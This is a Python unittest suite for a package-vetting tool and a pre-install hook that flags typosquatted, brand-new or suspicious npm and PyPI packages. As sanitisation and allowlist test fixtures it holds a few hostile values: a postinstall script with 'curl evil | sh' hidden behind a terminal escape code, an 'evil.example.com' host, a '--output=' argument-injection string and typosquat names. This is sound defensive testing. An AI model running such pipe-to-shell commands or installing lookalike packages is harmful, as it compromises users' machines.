#!/usr/bin/env python3
"""Tests for vet.py and hooks/pre_install_check.py (stdlib unittest). No network: _open is mocked.

Run: python3 -m unittest discover -s skills/package-vetter/scripts -p 'test_*.py'
"""
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock
from urllib.error import HTTPError, URLError
from urllib.parse import urlparse

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(os.path.dirname(HERE), "hooks"))
import vet  # noqa: E402
import pre_install_check as hook  # noqa: E402

NOW = datetime(2026, 12, 10, tzinfo=timezone.utc)
TOP = vet.load_top()


def iso(days_ago):
    return (NOW - timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%S.000Z")


def packument(name="goodpkg", created=900, versions=None, maintainers=1, **latest):
    """Synthetic npm metadata document. versions: [(version, days_ago, publisher)], last one is latest."""
    versions = versions or [("1.0.0", created, "alice"), ("1.1.0", 100, "alice")]
    docs = {}
    for ver, _, who in versions:
        docs[ver] = {"name": name, "version": ver, "license": "MIT", "_npmUser": {"name": who},
                     "repository": {"type": "git", "url": "git+https://github.com/example/%s.git" % name.split("/")[-1]}}
    docs[versions[-1][0]].update(latest)
    times = {"created": iso(created), "modified": iso(1)}
    times.update({ver: iso(d) for ver, d, _ in versions})
    return {"name": name, "dist-tags": {"latest": versions[-1][0]}, "versions": docs, "time": times,
            "maintainers": [{"name": "m%d" % i} for i in range(maintainers)]}


def pypi_doc(name="goodpkg", first=900, releases=12, wheel=True, **info):
    rel = {}
    for i in range(releases):
        days = first - i
        rel["1.%d" % i] = [{"upload_time_iso_8601": iso(days), "packagetype": "bdist_wheel" if wheel else "sdist",
                            "yanked": False}]
    base = {"name": name, "version": "1.%d" % (releases - 1), "license": "MIT", "classifiers": [],
            "project_urls": {"Source": "https://github.com/example/%s" % name}, "home_page": "", "yanked": False}
    base.update(info)
    return {"info": base, "releases": rel, "urls": rel["1.%d" % (releases - 1)]}


class Resp:
    def __init__(self, body):
        self.status, self.body = 200, json.dumps(body).encode()

    def read(self):
        return self.body

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


class FakeNet:
    """routes: URL substring -> body dict, an int HTTP status, or an exception instance."""

    def __init__(self, routes):
        self.routes, self.urls = routes, []

    def __call__(self, req, timeout):
        url = req.full_url
        self.urls.append(url)
        for key, val in self.routes.items():
            if url.endswith(key) or key in url:
                if isinstance(val, Exception):
                    raise val
                if isinstance(val, int):
                    raise HTTPError(url, val, "x", {}, None)
                return Resp(val)
        raise HTTPError(url, 404, "x", {}, None)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        patcher = mock.patch.dict(os.environ, {"PACKAGE_VETTER_CACHE": os.path.join(self.tmp, "cache")})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def run_vet(self, routes, eco, name, use_cache=False):
        net = FakeNet(routes)
        with mock.patch.object(vet, "_open", net):
            fetch = vet.Fetcher(timeout=1, use_cache=use_cache)
            return vet.vet_one(eco, name, TOP, fetch, NOW), net

    def ids(self, result):
        return {s["id"]: s for s in result["signals"]}


class TestTyposquat(unittest.TestCase):
    def check(self, eco, name, intended, kind):
        s = vet.typosquat(eco, name, TOP)
        self.assertIsNotNone(s, name)
        self.assertEqual((s["intended"], s["kind"]), (intended, kind))
        return s

    def test_swap(self):
        self.assertEqual(self.check("npm", "lodahs", "lodash", "swap")["severity"], "high")
        self.check("pypi", "reqeusts", "requests", "swap")

    def test_omission_and_addition(self):
        self.check("npm", "expres", "express", "omission")
        self.check("pypi", "requestss", "requests", "addition")

    def test_separator_variants(self):
        self.check("pypi", "pythondateutil", "python-dateutil", "separator")
        self.check("npm", "lru_cache", "lru-cache", "separator")

    def test_homoglyphs(self):
        self.check("npm", "l0dash", "lodash", "homoglyph")
        self.check("pypi", "djang0", "django", "homoglyph")

    def test_scoped(self):
        self.check("npm", "@type/node", "@types/node", "omission")

    def test_popular_names_are_not_flagged(self):
        for eco, name in [("npm", "react"), ("npm", "preact"), ("npm", "chalk"), ("npm", "chai"), ("npm", "ms"),
                          ("npm", "ws"), ("npm", "@types/node"), ("pypi", "numba"), ("pypi", "numpy"),
                          ("pypi", "Python_Dateutil")]:
            self.assertIsNone(vet.typosquat(eco, name, TOP), name)

    def test_unrelated_and_short_names_are_not_flagged(self):
        self.assertIsNone(vet.typosquat("npm", "my-totally-unique-lib", TOP))
        self.assertIsNone(vet.typosquat("npm", "mz", TOP))  # 1 edit from 'ms', but too short to tell

    def test_pep503_normalisation(self):
        self.assertEqual(vet.normalize("pypi", "Foo__Bar.baz"), "foo-bar-baz")
        self.assertEqual(vet.normalize("npm", "JSONStream"), "jsonstream")

    def test_osa_distance(self):
        self.assertEqual(vet.osa_distance("abcd", "abdc"), 1)
        self.assertEqual(vet.osa_distance("kitten", "sitting"), 3)


class TestNpm(Base):
    def test_clean_popular_package_ok(self):
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(maintainers=3),
                             "last-week/goodpkg": {"downloads": 900000}}, "npm", "goodpkg")
        self.assertEqual(r["verdict"], "OK")
        self.assertEqual(r["signals"], [])
        self.assertTrue(r["checked"])

    def test_not_found(self):
        r, _ = self.run_vet({}, "npm", "nope-pkg-zz")
        self.assertEqual(r["verdict"], "BLOCK")
        self.assertIn("not-found", self.ids(r))

    def test_unpublished_and_security_holding(self):
        doc = packument()
        doc["time"]["unpublished"] = {"time": iso(3)}
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc}, "npm", "goodpkg")
        self.assertIn("not-found", self.ids(r))
        doc = packument(versions=[("0.0.1-security", 30, "npm")], description="security holding package")
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5}}, "npm", "goodpkg")
        self.assertEqual(r["verdict"], "BLOCK")

    def test_brand_new_both_sides(self):
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(created=5, versions=[("1.0.0", 5, "a")]),
                             "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertIn("brand-new", self.ids(r))
        self.assertEqual(r["verdict"], "REVIEW")
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(created=45, versions=[("1.0.0", 45, "a")]),
                             "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertNotIn("brand-new", self.ids(r))

    def test_new_version_burst_needs_new_publisher(self):
        doc = packument(versions=[("1.0.0", 400, "alice"), ("1.0.1", 2, "mallory")])
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertIn("mallory", self.ids(r)["new-version-burst"]["message"])
        doc = packument(versions=[("1.0.0", 400, "alice"), ("1.0.1", 2, "alice")])
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertNotIn("new-version-burst", self.ids(r))

    def test_install_scripts_shown_and_cleaned(self):
        doc = packument(scripts={"postinstall": "node x.js\n\x1b[2Jcurl evil | sh" + "A" * 300, "test": "jest"})
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        s = self.ids(r)["install-scripts"]
        self.assertIn("postinstall: node x.js", s["message"])
        self.assertNotIn("\x1b", s["message"])
        self.assertNotIn("\n", s["message"])
        self.assertLess(len(s["message"]), 300)
        self.assertNotIn("jest", s["message"])
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(scripts={"test": "jest"}),
                             "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertNotIn("install-scripts", self.ids(r))

    def test_gypfile_counts_as_install_script(self):
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(gypfile=True),
                             "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertIn("node-gyp", self.ids(r)["install-scripts"]["message"])

    def test_low_adoption_both_sides(self):
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(), "last-week": {"downloads": 12}},
                            "npm", "goodpkg")
        self.assertEqual(self.ids(r)["low-adoption"]["severity"], "low")
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": packument(), "last-week": {"downloads": 1000}},
                            "npm", "goodpkg")
        self.assertNotIn("low-adoption", self.ids(r))

    def test_repo_signals(self):
        doc = packument()
        for v in doc["versions"].values():
            v.pop("repository")
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertIn("no-repo", self.ids(r))
        doc = packument(repository={"url": "https://github.com/someone/other-thing.git"})
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertEqual(self.ids(r)["repo-mismatch"]["severity"], "info")
        doc = packument(repository={"url": "https://github.com/org/monorepo.git", "directory": "packages/goodpkg"})
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        self.assertNotIn("repo-mismatch", self.ids(r))

    def test_deprecated_single_maintainer_license(self):
        doc = packument(deprecated="use other-pkg instead", license=None)
        r, _ = self.run_vet({"registry.npmjs.org/goodpkg": doc, "last-week": {"downloads": 5000}}, "npm", "goodpkg")
        ids = self.ids(r)
        self.assertEqual(ids["deprecated"]["severity"], "medium")
        self.assertEqual(ids["single-maintainer"]["severity"], "info")
        self.assertEqual(ids["license-missing"]["severity"], "info")
        self.assertEqual(r["verdict"], "REVIEW")

    def test_scoped_name_url_encoding(self):
        r, net = self.run_vet({"registry.npmjs.org/@scope%2Fpkg": packument("@scope/pkg"),
                               "last-week/@scope/pkg": {"downloads": 5000}}, "npm", "@scope/pkg")
        self.assertEqual(net.urls[0], "https://registry.npmjs.org/@scope%2Fpkg")
        self.assertEqual(net.urls[1], "https://api.npmjs.org/downloads/point/last-week/@scope/pkg")
        self.assertTrue(r["checked"])

    def test_typosquat_of_established_package_downgraded(self):
        r, _ = self.run_vet({"registry.npmjs.org/lodahs": packument("lodahs"),
                             "last-week": {"downloads": 2000000}}, "npm", "lodahs")
        self.assertEqual(self.ids(r)["typosquat"]["severity"], "low")
        r, _ = self.run_vet({"registry.npmjs.org/lodahs": packument("lodahs"),
                             "last-week": {"downloads": 40}}, "npm", "lodahs")
        self.assertEqual(r["verdict"], "BLOCK")
        # botted downloads on a young package do not count as established
        r, _ = self.run_vet({"registry.npmjs.org/lodahs": packument("lodahs", created=200),
                             "last-week": {"downloads": 2000000}}, "npm", "lodahs")
        self.assertEqual(r["verdict"], "BLOCK")


class TestPypi(Base):
    def test_ok_and_normalised_url(self):
        r, net = self.run_vet({"pypi.org/pypi/foo-bar/json": pypi_doc("foo-bar")}, "pypi", "Foo_Bar")
        self.assertEqual(net.urls, ["https://pypi.org/pypi/foo-bar/json"])
        self.assertEqual(r["verdict"], "OK")
        self.assertTrue(any("npm-only" in n for n in r["notes"]))

    def test_not_found(self):
        r, _ = self.run_vet({}, "pypi", "nope-pkg-zz")
        self.assertEqual(r["verdict"], "BLOCK")

    def test_brand_new_yanked_sdist(self):
        doc = pypi_doc(first=3, releases=1, wheel=False, yanked=True, yanked_reason="oops")
        r, _ = self.run_vet({"pypi.org/pypi/goodpkg/json": doc}, "pypi", "goodpkg")
        ids = self.ids(r)
        self.assertIn("brand-new", ids)
        self.assertEqual(ids["deprecated"]["severity"], "medium")
        self.assertEqual(ids["install-scripts"]["severity"], "low")

    def test_no_repo_and_license(self):
        r, _ = self.run_vet({"pypi.org/pypi/goodpkg/json": pypi_doc(project_urls={}, license="")}, "pypi", "goodpkg")
        self.assertIn("no-repo", self.ids(r))
        self.assertIn("license-missing", self.ids(r))
        doc = pypi_doc(license="", classifiers=["License :: OSI Approved :: MIT License"])
        r, _ = self.run_vet({"pypi.org/pypi/goodpkg/json": doc}, "pypi", "goodpkg")
        self.assertNotIn("license-missing", self.ids(r))


class TestNetwork(Base):
    def test_network_down_degrades_to_typosquat_only(self):
        r, net = self.run_vet({"registry": URLError("down")}, "npm", "lodahs")
        self.assertFalse(r["checked"])
        self.assertEqual([s["id"] for s in r["signals"]], ["typosquat"])
        self.assertTrue(any("typosquat check" in n for n in r["notes"]))
        r, _ = self.run_vet({"registry": URLError("down")}, "npm", "my-unique-thing")
        self.assertEqual(r["verdict"], "OK")
        self.assertFalse(r["checked"])

    def test_rate_limit_and_5xx_are_not_not_found(self):
        for code in (429, 503):
            r, _ = self.run_vet({"pypi.org": code}, "pypi", "my-unique-thing")
            self.assertNotIn("not-found", self.ids(r))
            self.assertFalse(r["checked"])

    def test_after_one_network_error_no_more_requests(self):
        net = FakeNet({"registry": URLError("down")})
        with mock.patch.object(vet, "_open", net):
            fetch = vet.Fetcher(timeout=1)
            for name in ("a-one", "b-two", "c-three"):
                vet.vet_one("npm", name, TOP, fetch, NOW)
        self.assertEqual(len(net.urls), 1)

    def test_cache_hit_and_expiry_and_404_cached(self):
        routes = {"registry.npmjs.org/goodpkg": packument(), "last-week": {"downloads": 5000}}
        self.run_vet(routes, "npm", "goodpkg", True)
        _, net = self.run_vet(routes, "npm", "goodpkg", True)
        self.assertEqual(net.urls, [])
        self.run_vet({}, "npm", "missing-zz", True)
        _, net = self.run_vet({}, "npm", "missing-zz", True)
        self.assertEqual(net.urls, [])
        with mock.patch.object(vet.time, "time", return_value=vet.time.time() + vet.CACHE_TTL + 5):
            _, net = self.run_vet(routes, "npm", "goodpkg", True)
        self.assertEqual(len(net.urls), 2)

    def test_errors_are_not_cached(self):
        self.run_vet({"registry": URLError("down")}, "npm", "goodpkg", True)
        _, net = self.run_vet({"registry.npmjs.org/goodpkg": packument(), "last-week": {"downloads": 5}},
                              "npm", "goodpkg", True)
        self.assertEqual(len(net.urls), 2)

    def test_host_allowlist(self):
        with self.assertRaises(ValueError):
            vet.Fetcher().get("https://evil.example.com/x")
        with self.assertRaises(ValueError):
            vet.Fetcher().get("http://pypi.org/pypi/x/json")

    def test_every_requested_host_is_allowlisted(self):
        net = FakeNet({"registry.npmjs.org/goodpkg": packument(), "last-week": {"downloads": 5},
                       "pypi.org": pypi_doc()})
        with mock.patch.object(vet, "_open", net):
            vet.vet_all([("npm", "goodpkg"), ("pypi", "goodpkg"), ("npm", "@a/b")], use_cache=False, now=NOW)
        self.assertTrue(net.urls)
        self.assertTrue(all(urlparse(u).hostname in vet.ALLOWED_HOSTS for u in net.urls))


class TestCli(Base):
    def cli(self, *argv, routes=None):
        out = io.StringIO()
        with mock.patch.object(vet, "_open", FakeNet(routes or {})), contextlib.redirect_stdout(out), \
                contextlib.redirect_stderr(io.StringIO()):
            code = vet.main(list(argv))
        return code, out.getvalue()

    def test_offline_makes_no_requests(self):
        net = FakeNet({})
        with mock.patch.object(vet, "_open", net), contextlib.redirect_stdout(io.StringIO()):
            code = vet.main(["--offline", "npm:lodahs", "pypi:numpy"])
        self.assertEqual(net.urls, [])
        self.assertEqual(code, 1)

    def test_exit_codes_and_fail_on(self):
        routes = {"registry.npmjs.org/goodpkg": packument(created=5, versions=[("1.0.0", 5, "a")]),
                  "last-week": {"downloads": 5000}}
        self.assertEqual(self.cli("npm:goodpkg", routes=routes)[0], 0)           # REVIEW < block
        self.assertEqual(self.cli("npm:goodpkg", "--fail-on", "review", routes=routes)[0], 1)
        self.assertEqual(self.cli("npm:nope-zz", "--fail-on", "never")[0], 0)
        self.assertEqual(self.cli("npm:nope-zz")[0], 1)

    def test_bad_usage_exit_2(self):
        for argv in (["lodash"], ["cargo:serde"], ["npm:../etc"], ["pypi:bad name"], ["npm:.hidden"], []):
            self.assertEqual(self.cli(*argv)[0], 2, argv)

    def test_json_output(self):
        code, out = self.cli("--json", "--offline", "npm:lodahs")
        data = json.loads(out)
        self.assertEqual(data["packages"][0]["verdict"], "BLOCK")
        self.assertEqual(data["packages"][0]["signals"][0]["intended"], "lodash")


class TestDiff(Base):
    def git(self, *args):
        env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1",
                   GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.com",
                   GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@example.com")
        subprocess.run(["git"] + list(args), cwd=self.repo, env=env, check=True, capture_output=True)

    def write(self, path, text):
        full = os.path.join(self.repo, path)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "w") as fh:
            fh.write(text)

    def setUp(self):
        super().setUp()
        self.repo = os.path.join(self.tmp, "repo")
        os.makedirs(self.repo)
        self.git("init", "-q")
        self.write("package.json", json.dumps({"dependencies": {"react": "^18"}}))
        self.write("requirements.txt", "requests==2.0\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "base")

    def test_only_new_deps(self):
        self.write("package.json", json.dumps({"dependencies": {"react": "^18", "lodahs": "1.0.0",
                                                                "local": "file:../x", "alias": "npm:real-pkg@^1"},
                                               "devDependencies": {"gh": "user/repo"}}))
        self.write("requirements.txt", "requests==2.0\nreqeusts>=1 # typo\n-r other.txt\n-e .\n"
                                       "pkg @ https://x.test/p.whl\nFlask[async]>=2\n")
        self.write("sub/pyproject.toml", '[project]\ndependencies = ["numpy>=1", "Some_Thing"]\n'
                                         '[tool.poetry.dependencies]\npython = "^3.11"\nlocal = {path = "../x"}\n')
        with mock.patch.dict(os.environ, {"GIT_CONFIG_GLOBAL": os.devnull}):
            found = vet.diff_new_deps("HEAD", self.repo)
        self.assertEqual(sorted(found), sorted([("npm", "lodahs"), ("npm", "real-pkg"), ("pypi", "reqeusts"),
                                                ("pypi", "flask"), ("pypi", "numpy"), ("pypi", "some-thing")]))

    def test_no_changes_and_bad_base(self):
        with mock.patch.dict(os.environ, {"GIT_CONFIG_GLOBAL": os.devnull}):
            self.assertEqual(vet.diff_new_deps("HEAD", self.repo), [])
            with self.assertRaises(ValueError):
                vet.diff_new_deps("--output=/tmp/x", self.repo)
            with self.assertRaises(ValueError):
                vet.diff_new_deps("no-such-ref", self.repo)
            with self.assertRaises(ValueError):
                vet.diff_new_deps("HEAD", self.tmp)  # not a repo

    def test_cli_diff_offline(self):
        self.write("requirements.txt", "requests==2.0\nreqeusts\n")
        out = io.StringIO()
        with mock.patch.dict(os.environ, {"GIT_CONFIG_GLOBAL": os.devnull}), contextlib.redirect_stdout(out):
            code = vet.main(["--diff", "-C", self.repo, "--offline", "--json"])
        self.assertEqual(code, 1)
        self.assertEqual([p["name"] for p in json.loads(out.getvalue())["packages"]], ["reqeusts"])


class TestHookParsing(unittest.TestCase):
    def p(self, cmd):
        return hook.packages_from_command(cmd)

    def test_npm_family(self):
        self.assertEqual(self.p("npm install lodahs"), [("npm", "lodahs")])
        self.assertEqual(self.p("npm i -D typescript@5.4 @types/node@^20"),
                         [("npm", "typescript"), ("npm", "@types/node")])
        self.assertEqual(self.p("pnpm add -D vitest"), [("npm", "vitest")])
        self.assertEqual(self.p("yarn add react@18.2.0 react-dom"), [("npm", "react"), ("npm", "react-dom")])
        self.assertEqual(self.p("bun add zod"), [("npm", "zod")])
        self.assertEqual(self.p("npm install --registry https://r.example.com foo"), [("npm", "foo")])
        self.assertEqual(self.p("npm i my-alias@npm:real-pkg@1"), [("npm", "real-pkg")])

    def test_npm_skips(self):
        for cmd in ("npm install", "npm ci", "npm run build", "npm i ./local ../x file:../y",
                    "npm i user/repo git+https://github.com/a/b.git https://x.test/p.tgz", "yarn", "pnpm install",
                    "npm view lodash", "echo npm install lodash"):
            self.assertEqual(self.p(cmd), [], cmd)

    def test_pip_family(self):
        self.assertEqual(self.p("pip install reqeusts"), [("pypi", "reqeusts")])
        self.assertEqual(self.p("pip3 install -U 'requests[security]>=2' flask==3.0"),
                         [("pypi", "requests"), ("pypi", "flask")])
        self.assertEqual(self.p("python3 -m pip install --user numpy"), [("pypi", "numpy")])
        self.assertEqual(self.p("uv pip install -i https://x.test/simple polars"), [("pypi", "polars")])
        self.assertEqual(self.p("uv add --dev pytest"), [("pypi", "pytest")])
        self.assertEqual(self.p("poetry add -G dev black@^24"), [("pypi", "black")])

    def test_pip_skips(self):
        for cmd in ("pip install -r requirements.txt", "pip install -e .", "pip install ./dist/x.whl",
                    "pip install git+https://github.com/a/b", "pip install -c c.txt", "pip list",
                    "uv sync", "poetry install"):
            self.assertEqual(self.p(cmd), [], cmd)

    def test_chains_wrappers_and_newlines(self):
        self.assertEqual(self.p("cd app && npm i foo; sudo pip install bar\nCI=1 yarn add baz | tee log"),
                         [("npm", "foo"), ("pypi", "bar"), ("npm", "baz")])
        self.assertEqual(self.p("npm i foo foo"), [("npm", "foo")])

    def test_redirects_comments_and_lookalike_prefixes(self):
        self.assertEqual(self.p("npm install lodash 2>&1 | tail -5"), [("npm", "lodash")])
        self.assertEqual(self.p("pip install requests > out.txt 2> err.txt"), [("pypi", "requests")])
        self.assertEqual(self.p("# install deps\nnpm i lodahs  # the typo"), [("npm", "lodahs")])
        self.assertEqual(self.p("npm i http-server github-slugger https-proxy-agent"),
                         [("npm", "http-server"), ("npm", "github-slugger"), ("npm", "https-proxy-agent")])
        self.assertEqual(self.p("npm i 'unbalanced\npip install ok"), [("pypi", "ok")])


class TestHookOutput(unittest.TestCase):
    def run_hook(self, payload, results=None, raw=None):
        out, err = io.StringIO(), io.StringIO()
        fake = mock.Mock(return_value=results or [])
        code = hook.run_hook(io.StringIO(raw if raw is not None else json.dumps(payload)), out, err, vet_all=fake)
        return code, out.getvalue(), err.getvalue(), fake

    def res(self, name, verdict, checked=True, signals=None):
        return {"ecosystem": "npm", "name": name, "verdict": verdict, "checked": checked,
                "signals": signals or [], "notes": []}

    def test_ask_on_block(self):
        sig = [{"id": "typosquat", "severity": "high", "message": "looks like 'lodash'"}]
        code, out, _, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "npm i lodahs"}},
                                        [self.res("lodahs", "BLOCK", signals=sig)])
        self.assertEqual(code, 0)
        h = json.loads(out)["hookSpecificOutput"]
        self.assertEqual((h["hookEventName"], h["permissionDecision"]), ("PreToolUse", "ask"))
        self.assertIn("lodash", h["permissionDecisionReason"])

    def test_silent_when_ok_or_not_an_install(self):
        _, out, _, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "npm i react"}},
                                     [self.res("react", "OK")])
        self.assertEqual(out, "")
        _, out, _, fake = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "ls -la"}})
        self.assertEqual(out, "")
        fake.assert_not_called()
        _, out, _, fake = self.run_hook({"tool_name": "Read", "tool_input": {"file_path": "x"}})
        fake.assert_not_called()

    def test_network_down_says_typosquat_only_and_never_denies(self):
        sig = [{"id": "typosquat", "severity": "high", "message": "looks like 'lodash'"}]
        _, out, _, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "npm i lodahs"}},
                                     [self.res("lodahs", "BLOCK", checked=False, signals=sig)])
        h = json.loads(out)["hookSpecificOutput"]
        self.assertEqual(h["permissionDecision"], "ask")
        self.assertIn("typosquat check only", h["permissionDecisionReason"])
        _, out, err, _ = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "npm i fine"}},
                                       [self.res("fine", "OK", checked=False)])
        self.assertEqual(out, "")
        self.assertIn("unreachable", err)

    def test_invalid_names_are_not_vetted(self):
        _, out, _, fake = self.run_hook({"tool_name": "Bash", "tool_input": {"command": "npm i .hidden _x"}})
        self.assertEqual(out, "")
        fake.assert_not_called()

    def test_bad_input_and_internal_error_allow(self):
        code, out, err, _ = self.run_hook(None, raw="{not json")
        self.assertEqual((code, out), (0, ""))
        self.assertIn("internal error", err)
        out, err = io.StringIO(), io.StringIO()
        boom = mock.Mock(side_effect=RuntimeError("x"))
        hook.run_hook(io.StringIO(json.dumps({"tool_name": "Bash", "tool_input": {"command": "npm i a"}})),
                      out, err, vet_all=boom)
        self.assertEqual(out.getvalue(), "")

    def test_end_to_end_with_real_vet_offline_network(self):
        payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": "pip install reqeusts"}})
        out, err = io.StringIO(), io.StringIO()
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"PACKAGE_VETTER_CACHE": d}), \
                mock.patch.object(vet, "_open", FakeNet({"pypi.org": URLError("offline")})):
            hook.run_hook(io.StringIO(payload), out, err)
        reason = json.loads(out.getvalue())["hookSpecificOutput"]["permissionDecisionReason"]
        self.assertIn("requests", reason)
        self.assertIn("typosquat check only", reason)


if __name__ == "__main__":
    unittest.main()
